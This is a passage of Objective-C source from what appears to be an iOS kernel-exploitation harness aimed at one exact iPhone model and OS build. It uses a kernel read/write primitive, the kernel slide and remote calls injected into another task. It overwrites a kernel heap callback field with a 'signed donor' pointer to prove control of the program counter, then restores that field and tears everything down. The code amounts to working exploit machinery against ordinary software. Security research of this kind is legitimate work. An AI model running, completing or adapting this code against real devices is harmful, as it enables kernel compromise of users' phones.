    report[@"createdInterfaceIdentityVerified"] = @(interfaceCreated);
    report[@"interfaceCreationObserved"] = @(interfaceCreated);
    failureStage = @"interface-creation-observation";
    if (!interfaceCreated) goto cleanup;

    BOOL stockCallbackObserved =
        CNDPhysicalBluetoothSelectorObserveCreatedInterfaceCallback(
            controllerCookie, createdBSDName, callerPID,
            CNDPhysicalBluetoothSelectorStaticEtherCheckMulti +
                g_kernel_slide,
            @"stock-ether-check-multi",
            report,
            &observedInterfaceObject, &observedBackingIfnet);
    failureStage = @"stock-callback-observation";
    if (!stockCallbackObserved) goto cleanup;

    postInterfaceSample = [CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
        @"post-interface-observation", targetTask, remoteConnection,
        observedInterfaceObject) mutableCopy];
    BOOL lifecycleIfnetIdentityExact =
        [postInterfaceSample[@"ifnet"] isEqualToString:
            CNDPhysicalBluetoothBrokerHex(observedBackingIfnet)];
    postInterfaceSample[@"ifnetIdentityExact"] = @(
        lifecycleIfnetIdentityExact);
    lifecyclePostInterfaceExact =
        [postInterfaceSample[@"chainExact"] boolValue] &&
        lifecycleIfnetIdentityExact;
    [lifecycleTimeline addObject:[postInterfaceSample copy]];
    report[@"lifecyclePostInterfaceExact"] = @(
        lifecyclePostInterfaceExact);
    failureStage = @"lifecycle-post-interface";
    if (!lifecyclePostInterfaceExact) goto cleanup;

    observedRawString = [report[
        @"createdInterfaceObservationCheckMultiRaw"]
        isKindOfClass:NSString.class]
        ? report[@"createdInterfaceObservationCheckMultiRaw"] : @"";
    observedStockRaw = strtoull(
        observedRawString.UTF8String ?: "", NULL, 0);
    failureStage = @"signed-donor-preflight";
    if (!CNDPhysicalBluetoothSelectorPrepareSignedDonorCanary(
            &signedDonorCanary, observedBackingIfnet,
            observedStockRaw, report)) {
        goto cleanup;
    }
    report[@"callbackFieldMutationWindow"] =
        @"one exact AF_INET join/leave discriminator only; checked restoration precedes every post-armed target action";

    BOOL signedDonorCallbackConsumed =
        CNDPhysicalBluetoothSelectorConsumeSignedDonorCallback(
            remoteScratch, controllerCookie, createdBSDName, nonce,
            callerPID, targetTask, remoteConnection,
            observedInterfaceObject, observedBackingIfnet,
            &signedDonorCanary,
            lifecycleTimeline, report);
    failureStage = @"signed-donor-callback-consumption";
    if (!signedDonorCallbackConsumed) goto cleanup;
    failureStage = @"cleanup";

cleanup: {
        /* This verification is deliberately first and uses only the shared
         * checked KRW owner.  It does not depend on RemoteCall still being
         * healthy, so every post-arm failure path repairs the mutable heap
         * callback field before target-side teardown continues. */
        BOOL callbackFieldFinalRestored =
            !signedDonorCanary.writeAttempted;
        if (signedDonorCanary.snapshotCaptured) {
            callbackFieldFinalRestored =
                CNDPhysicalBluetoothSelectorRestoreSignedDonorCanary(
                    &signedDonorCanary, @"Final", report);
        }
        BOOL callbackFieldCleanupComplete =
            !signedDonorCanary.writeAttempted ||
                callbackFieldFinalRestored;
        report[@"callbackFieldWriteAttempted"] = @(
            signedDonorCanary.writeAttempted);
        report[@"callbackFieldImmediateRestored"] = @(
            signedDonorCanary.immediateRestored);
        report[@"callbackFieldFinalRestored"] = @(
            callbackFieldFinalRestored);
        report[@"callbackFieldCleanupComplete"] = @(
            callbackFieldCleanupComplete);

        if (targetTask != 0 && MACH_PORT_VALID(remoteConnection)) {
            [lifecycleTimeline addObject:
                CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                    @"pre-connection-close", targetTask,
                    remoteConnection, observedInterfaceObject)];
        }
        NSDictionary<NSString *, id> *lifecycleSummary =
            CNDPhysicalBluetoothSelectorSummarizeLifecycleTimeline(
                lifecycleTimeline);
        report[@"lifecycleTimeline"] = lifecycleTimeline;
        report[@"lifecycleTimelineSummary"] = lifecycleSummary;
        report[@"lifecycleTimelinePhysicalRunCompleted"] = @(
            lifecycleTimeline.count > 0);
        report[@"lifecycleTimelineClaimedTransition"] =
            lifecycleSummary[@"transitionObserved"] ?: @NO;
        report[@"lifecycleTimelineTransitionCause"] =
            lifecycleSummary[@"transitionCause"] ?:
                @"no-transition-observed";

        kern_return_t connectionServiceRelease =
            MACH_PORT_VALID(targetConnectionService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    targetConnectionService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (targetConnectionServiceCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"targetConnectionServiceReleaseResult"] = @(
            connectionServiceRelease);

        kern_return_t connectionClose = MACH_PORT_VALID(remoteConnection)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceClose",
                    remoteConnection, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (remoteConnectionCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"remoteConnectionCloseResult"] = @(connectionClose);

        BOOL interfaceRemovalVerified = !selectorCallAttempted;
        NSArray<NSDictionary<NSString *, id> *> *interfacesAfterClose = @[];
        NSArray<NSDictionary<NSString *, id> *> *remainingCandidates = @[];
        if (selectorCallAttempted && connectionClose == KERN_SUCCESS) {
            for (unsigned int poll = 0;
                 poll < CND_BT_SELECTOR_CLEANUP_POLLS; poll++) {
                interfacesAfterClose =
                    CNDPhysicalBluetoothSelectorInterfaces();
                remainingCandidates =
                    CNDPhysicalBluetoothSelectorNewPrefixedInterfaces(
                        beforeIDs, interfacesAfterClose, nil);
                NSSet<NSString *> *currentIDs =
                    CNDPhysicalBluetoothSelectorRegistryIDs(
                        interfacesAfterClose);
                BOOL exactGone = createdRegistryID.length > 0
                    ? ![currentIDs containsObject:createdRegistryID]
                    : remainingCandidates.count == 0;
                if (exactGone && remainingCandidates.count == 0) {
                    interfaceRemovalVerified = YES;
                    break;
                }
                if (poll + 1 < CND_BT_SELECTOR_CLEANUP_POLLS) {
                    usleep(CND_BT_SELECTOR_POLL_US);
                }
            }
        }
        report[@"interfacesAfterConnectionClose"] = interfacesAfterClose;
        report[@"remainingCreatedInterfaceCandidates"] = remainingCandidates;
        report[@"createdInterfaceRemoved"] = @(
            createdRegistryID.length > 0 && interfaceRemovalVerified);
        report[@"interfaceCleanupVerified"] = @(interfaceRemovalVerified);

        kern_return_t serviceRelease = MACH_PORT_VALID(remoteService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    remoteService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : KERN_SUCCESS;
        report[@"remoteServiceReleaseResult"] = @(serviceRelease);

        int64_t scratchUnmap = remoteScratch && remoteScratch != UINT64_MAX
            ? (sessionInitialized && remote_call_current_success()
                ? (int64_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "munmap",
                    remoteScratch, PAGE_SIZE, 0, 0, 0, 0, 0, 0)
                : -1)
            : 0;
        report[@"remoteScratchUnmapResult"] = @(scratchUnmap);

        int destroyResult = sessionInitialized || remote_call_has_local_state()
            ? destroy_remote_call() : 0;
        BOOL remoteSessionClosed = !remote_call_has_local_state();
        report[@"remoteCallDestroyResult"] = @(destroyResult);
        report[@"remoteSessionClosed"] = @(remoteSessionClosed);
        report[@"callerPIDAtCompletion"] = @(getpid());
        report[@"callerIdentityStable"] = @(getpid() == callerPID);

        BOOL effectProved =
            selectorDispatched &&
            [report[@"selectorResult"] intValue] == KERN_SUCCESS &&
            ![report[@"controllerCookie"] isEqualToString:
                CNDPhysicalBluetoothBrokerHex(0)] &&
            [report[@"selectorStackArgumentABIVerified"] boolValue] &&
            [report[@"interfaceCreationObserved"] boolValue];
        BOOL callbackObservationCleanupComplete =
            ![report[@"createdInterfaceObservationAttempted"] boolValue] ||
            [report[@"createdInterfaceObservationServiceReleased"] boolValue];
        report[@"createdInterfaceObservationCleanupComplete"] = @(
            callbackObservationCleanupComplete);
        BOOL cleanupComplete =
            connectionServiceRelease == KERN_SUCCESS &&
            connectionClose == KERN_SUCCESS && interfaceRemovalVerified &&
            serviceRelease == KERN_SUCCESS && scratchUnmap == 0 &&
            destroyResult == 0 && remoteSessionClosed &&
            callbackFieldCleanupComplete &&
            callbackObservationCleanupComplete &&
            (![report[@"callbackConsumptionAttempted"] boolValue] ||
                [report[@"callbackConsumptionCleanupComplete"] boolValue]) &&
            getpid() == callerPID;
        BOOL lifecycleProved = effectProved && cleanupComplete;
        BOOL signedDonorSourceProved =
            signedDonorCanary.snapshotCaptured &&
            signedDonorCanary.armed &&
            signedDonorCanary.immediateRestored &&
            callbackFieldFinalRestored &&
            [report[@"callbackConsumerInstructionsExact"] boolValue] &&
            [report[@"callbackDonorPointerExact"] boolValue] &&
            [report[@"callbackDonorInstructionsExact"] boolValue] &&
            [report[@"callbackDonorDispatchSlotIdle"] boolValue];
        BOOL signedDonorCallbackProved = lifecycleProved &&
            signedDonorSourceProved &&
            [report[@"createdInterfaceStockCheckMultiObserved"] boolValue];
        BOOL signedDonorCallbackConsumptionProved =
            signedDonorCallbackProved &&
            [report[@"callbackConsumptionProved"] boolValue];
        report[@"selectorZeroInterfaceCreationProved"] = @(effectProved);
        report[@"cleanupComplete"] = @(cleanupComplete);
        report[@"bluetoothIOUserEthernetSelectorZeroLifecycleProved"] = @(
            lifecycleProved);
        report[@"bluetoothIOUserEthernetSelectorZeroStockCallbackLifecycleProved"] = @(
            lifecycleProved &&
            [report[@"createdInterfaceStockCheckMultiObserved"] boolValue]);
        report[@"bluetoothIOUserEthernetSelectorZeroStockCallbackConsumptionLifecycleProved"] = @NO;
        report[@"bluetoothIOUserEthernetSelectorZeroSignedDonorSourceProved"] = @(
            signedDonorSourceProved);
        report[@"bluetoothIOUserEthernetSelectorZeroSignedDonorChosenPCCallbackLifecycleProved"] = @(
            signedDonorCallbackProved);
        report[@"bluetoothIOUserEthernetSelectorZeroSignedDonorChosenPCCallbackConsumptionLifecycleProved"] = @(
            signedDonorCallbackConsumptionProved);
        if (signedDonorCallbackConsumptionProved) {
            report[@"evidenceClass"] = @"physical-proved";
            report[@"result"] =
                @"physical-bluetooth-iouserethernet-selector-zero-signed-donor-chosen-pc-callback-consumption-lifecycle-proved";
            report[@"failureStage"] = @"";
        } else {
            report[@"evidenceClass"] = @"physical-negative";
            if (bootstrapLivenessFailure) {
                report[@"result"] = cleanupComplete
                    ? @"failed-remotecall-bootstrap-liveness"
                    : @"failed-remotecall-bootstrap-liveness-cleanup";
            } else if (signedDonorCallbackProved &&
                ![report[@"callbackConsumptionProved"] boolValue]) {
                report[@"result"] =
                    [report[@"callbackConsumptionCleanupComplete"] boolValue]
                    ? @"failed-bluetooth-iouserethernet-signed-donor-callback-consumption"
                    : @"failed-bluetooth-iouserethernet-signed-donor-callback-consumption-cleanup";
            } else if (lifecycleProved && signedDonorSourceProved &&
                ![report[@"createdInterfaceStockCheckMultiObserved"]
                    boolValue]) {
                report[@"result"] =
                    @"failed-bluetooth-iouserethernet-stock-callback-observation";
            } else if (!callbackFieldCleanupComplete) {
                report[@"result"] =
                    @"failed-bluetooth-iouserethernet-callback-field-cleanup";
            } else {
                report[@"result"] = cleanupComplete
                    ? @"failed-bluetooth-iouserethernet-selector-zero"
                    : @"failed-bluetooth-iouserethernet-selector-zero-cleanup";
            }
            report[@"failureStage"] = failureStage ?: @"unknown";
        }
    }

    CFRelease(serialized);
    CNDPhysicalBluetoothSelectorPersist(report);
    return [report copy];
}

BOOL CNDPhysicalBluetoothIOUserEthernetSelectorProbeIsSupported(
    NSString * _Nullable * _Nullable reasonOut)
{
    NSString *reason = nil;
    BOOL supported =
        CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsSupported(&reason);
    if (reasonOut) {
        *reasonOut = supported
            ? @"Exact physical iPhone17,2 / 23A341 selector-0 target matched."
            : reason;
    }
    return supported;
}

BOOL CNDPhysicalBluetoothIOUserEthernetSelectorProbeIsRunning(void)
{
    return __sync_fetch_and_add(
        &gCNDPhysicalBluetoothSelectorProbeRunning, 0) != 0;
}

void CNDPhysicalBluetoothIOUserEthernetSelectorProbeRun(
    CNDPhysicalBluetoothIOUserEthernetSelectorProbeCompletion completion)
{
    if (!__sync_bool_compare_and_swap(
            &gCNDPhysicalBluetoothSelectorProbeRunning, 0, 1)) {
        NSDictionary *report = @{
            @"schema": @CND_BT_SELECTOR_SCHEMA,
            @"schemaVersion": @13,
            @"evidenceClass": @"not-run",
            @"result": @"refused-already-running",
        };
        if (completion) completion(report);
        return;
    }

    dispatch_async(dispatch_get_global_queue(
        QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSDictionary<NSString *, id> *report =
                CNDPhysicalBluetoothIOUserEthernetSelectorProbeRunOnce();
            __sync_lock_release(&gCNDPhysicalBluetoothSelectorProbeRunning);
            if (completion) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    completion(report);
                });
            }
        }
    });
}
